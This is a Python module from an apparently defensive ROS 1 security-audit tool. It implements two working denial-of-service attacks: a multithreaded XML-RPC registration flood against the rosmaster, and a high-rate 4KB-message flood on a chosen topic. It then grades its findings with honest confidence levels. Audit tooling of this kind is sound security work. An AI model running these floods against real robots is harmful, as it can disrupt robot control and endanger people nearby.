"""Structured ROS 1 DoS module.

Strategy A (Master Flood): saturates the rosmaster XML-RPC interface with
concurrent publisher/subscriber registration calls. Effective because the
ROS 1 rosmaster is single-threaded.

Strategy B (Topic Flood): publishes large volumes of std_msgs/String messages
to the target topic at maximum frequency, saturating subscriber buffers.

Selection: if `params.topic` is provided, run Topic Flood.
Otherwise, run Master Flood."""
from __future__ import annotations

import os
import threading
import time

from rosario_contracts import (
    xmlrpc_proxy,
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    install_graceful_sigterm,
)

FLOOD_THREADS = 20


class ROS1DosModule(AttackModule):
    MODULE_NAME = "ros1_dos"
    ROS_VERSION = "1"
    PHASE = "post"
    DEFAULT_DURATION = 20
    DESCRIPTION = "Structured DoS: XML-RPC Master Flood (without a topic) or massive Topic Flood (with a topic)."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = ["topic", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        os.environ["ROS_MASTER_URI"] = params.master_uri

        if params.topic:
            return self._topic_flood(params)
        return self._master_flood(params)

    # ── Estrategia A: Master Flood XML-RPC ───────────────────────────────────

    def _master_flood(self, params: TargetParams) -> AuditReportSchema:
        self.log.info(
            f"Starting Master Flood against {params.master_uri} "
            f"({FLOOD_THREADS} threads, duration={params.duration_seconds}s)"
        )

        call_count = 0
        error_count = 0
        lock = threading.Lock()
        stop_event = threading.Event()

        def _flood_worker(thread_id: int):
            nonlocal call_count, error_count
            master = xmlrpc_proxy(params.master_uri)
            caller = f"/rosario_flood_{thread_id}"
            i = 0
            while not stop_event.is_set():
                try:
                    fake_topic = f"/rosario_flood_{thread_id}_{i}"
                    master.registerPublisher(
                        caller, fake_topic,
                        "std_msgs/String",
                        f"http://127.0.0.1:{30000 + thread_id}"
                    )
                    master.unregisterPublisher(caller, fake_topic, f"http://127.0.0.1:{30000 + thread_id}")
                    with lock:
                        call_count += 1
                    i += 1
                except Exception:
                    with lock:
                        error_count += 1

        threads = [threading.Thread(target=_flood_worker, args=(i,), daemon=True) for i in range(FLOOD_THREADS)]
        for t in threads:
            t.start()

        start = time.time()
        end_time = start + params.duration_seconds
        while time.time() < end_time:
            time.sleep(2)
            with lock:
                self.log.info(f"Master Flood: {call_count} XML-RPC calls, {error_count} errors")
                elapsed = time.time() - start
                self.log.progress(elapsed / params.duration_seconds, f"flood XML-RPC · {call_count} calls")
        self.log.progress(1.0, "finished")

        stop_event.set()
        for t in threads:
            t.join(timeout=2)

        self.log.success(f"Master Flood complete: {call_count} calls in {params.duration_seconds}s")

        # HIGH/confirmed would require measuring real degradation (e.g. registration latency of a
        # legitimate node during the flood) — this module does not do that; it only counts calls
        # accepted calls. Honestly reported as MEDIUM/potential, like ros2_dos with its
        # Discovery Storm (same pattern: generates real load, does not measure the effect on the target).
        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=Severity.MEDIUM,
            summary=f"Master Flood ROS 1: {call_count} XML-RPC calls in {params.duration_seconds}s (degradation not measured)",
            findings=[
                Finding(
                    title="Master Flood XML-RPC ejecutado",
                    description=f"Issued {call_count} concurrent XML-RPC calls to the rosmaster "
                                f"in {params.duration_seconds}s with {FLOOD_THREADS} threads. "
                                f"The ROS 1 rosmaster is single-threaded, so it could theoretically be blocked "
                                f"processing these requests — but this module does not measure latency or "
                                f"the master's actual availability during the flood; only accepted calls are counted.",
                    evidence=f"Calls: {call_count} | Errors: {error_count} | Threads: {FLOOD_THREADS}",
                    severity=Severity.MEDIUM,
                    confidence="potential",
                )
            ],
            success=True,
        )

    # ── Strategy B: Topic Flood ─────────────────────────────────────────────

    def _topic_flood(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        from std_msgs.msg import String

        topic = params.topic
        self.log.info(f"Starting Topic Flood on {topic} for {params.duration_seconds}s")
        self.log.warning("Flood publishing — may saturate subscriber buffers")

        rospy.init_node("rosario_topic_flood", anonymous=True, disable_signals=True)
        install_graceful_sigterm("flood cancelled")
        pub = rospy.Publisher(topic, String, queue_size=1000)

        msg_count = 0
        max_subs = 0
        payload = "A" * 4096  # 4KB per message to maximize load
        start_time = time.time()
        end_time = start_time + params.duration_seconds
        rate = rospy.Rate(1000)  # try 1000 Hz

        last_pct = -5
        try:
            while time.time() < end_time and not rospy.is_shutdown():
                pub.publish(String(data=f"ROSARIO_FLOOD_{msg_count}_{payload}"))
                msg_count += 1
                max_subs = max(max_subs, pub.get_num_connections())

                if msg_count % 500 == 0:
                    elapsed = time.time() - start_time
                    freq = msg_count / max(elapsed, 0.001)
                    self.log.warning(f"[TOPIC FLOOD] {msg_count} msgs @ {freq:.0f} Hz on {topic}")
                    pct = int(100 * elapsed / max(params.duration_seconds, 1))
                    if pct - last_pct >= 5:
                        self.log.progress(elapsed / params.duration_seconds, f"flood · {msg_count} msgs")
                        last_pct = pct

                rate.sleep()
            self.log.progress(1.0, "finished")
        except Exception as e:
            self.log.warning(f"Topic Flood error: {e}")
        finally:
            try:
                rospy.signal_shutdown("Topic flood complete")
            except Exception:
                pass

        elapsed = time.time() - start_time
        avg_hz = msg_count / max(elapsed, 0.001)

        self.log.success(f"Topic Flood complete: {msg_count} messages @ {avg_hz:.0f} Hz on {topic}")

        # CRITICAL/confirmed only if at least one subscriber was connected during the flood
        # (same gate as ros1_inject) — publishing without receivers shows that the topic is
        # writable at a high rate; it does not show that any real consumer is saturated.
        if max_subs > 0:
            flood_severity = Severity.CRITICAL
            flood_confidence = "confirmed"
            flood_desc = (
                f"Published {msg_count} 4KB messages to '{topic}' at an average of {avg_hz:.0f} Hz "
                f"for {elapsed:.1f}s with {max_subs} connected subscriber(s). Their subscriber buffers "
                "may be overwhelmed, causing legitimate message loss or blocking robot processing."
            )
        else:
            flood_severity = Severity.MEDIUM
            flood_confidence = "potential"
            flood_desc = (
                f"Published {msg_count} 4KB messages to '{topic}' at an average of {avg_hz:.0f} Hz "
                f"for {elapsed:.1f}s, but no subscribers were connected: the topic accepts "
                f"unauthenticated flood publishing, although no impact on any "
                f"real consumer."
            )

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=flood_severity,
            summary=f"Topic Flood ROS 1: {msg_count} messages on {topic} (average {avg_hz:.0f} Hz, "
                    f"{'effect confirmed' if max_subs > 0 else 'no confirmed effect'})",
            findings=[
                Finding(
                    title=f"Topic Flood on {topic}" + (" (effect confirmed)" if max_subs > 0 else " (no confirmed effect)"),
                    description=flood_desc,
                    evidence=f"Messages: {msg_count} | Freq: {avg_hz:.0f} Hz | Payload: 4KB/msg | Subs: {max_subs}",
                    severity=flood_severity,
                    confidence=flood_confidence,
                ),
                Finding(
                    title="Topic without rate limiting or publisher authentication",
                    description=f"Any node can publish to '{topic}' without rate limiting "
                                f"or authentication. TCPROS does not implement flow control "
                                f"between publisher and subscriber.",
                    evidence=f"topic: {topic}, master_uri: {params.master_uri}",
                    severity=Severity.HIGH,
                ),
            ],
            success=True,
        )
